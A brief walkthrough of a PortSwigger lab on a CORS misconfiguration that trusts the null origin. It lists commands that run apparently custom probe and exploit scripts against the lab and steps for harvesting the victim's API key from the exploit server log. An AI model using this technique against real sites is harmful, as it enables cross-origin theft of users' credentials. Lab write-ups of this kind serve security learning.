# CORS vulnerability with trusted null origin

https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack

## Exploit

1. Log in (`wiener:peter`), then `python -m lib.cors.probe <lab-url> --session <session-cookie> --path /accountDetails --origin null` — only `Origin: null` is reflected in `Access-Control-Allow-Origin` with `Access-Control-Allow-Credentials: true`.
2. `python -m lib.cors.null <lab-url> <exploit-url> --path /accountDetails`
3. Click "Access log" on the exploit server, copy the victim's `apikey`, and submit it as the solution.
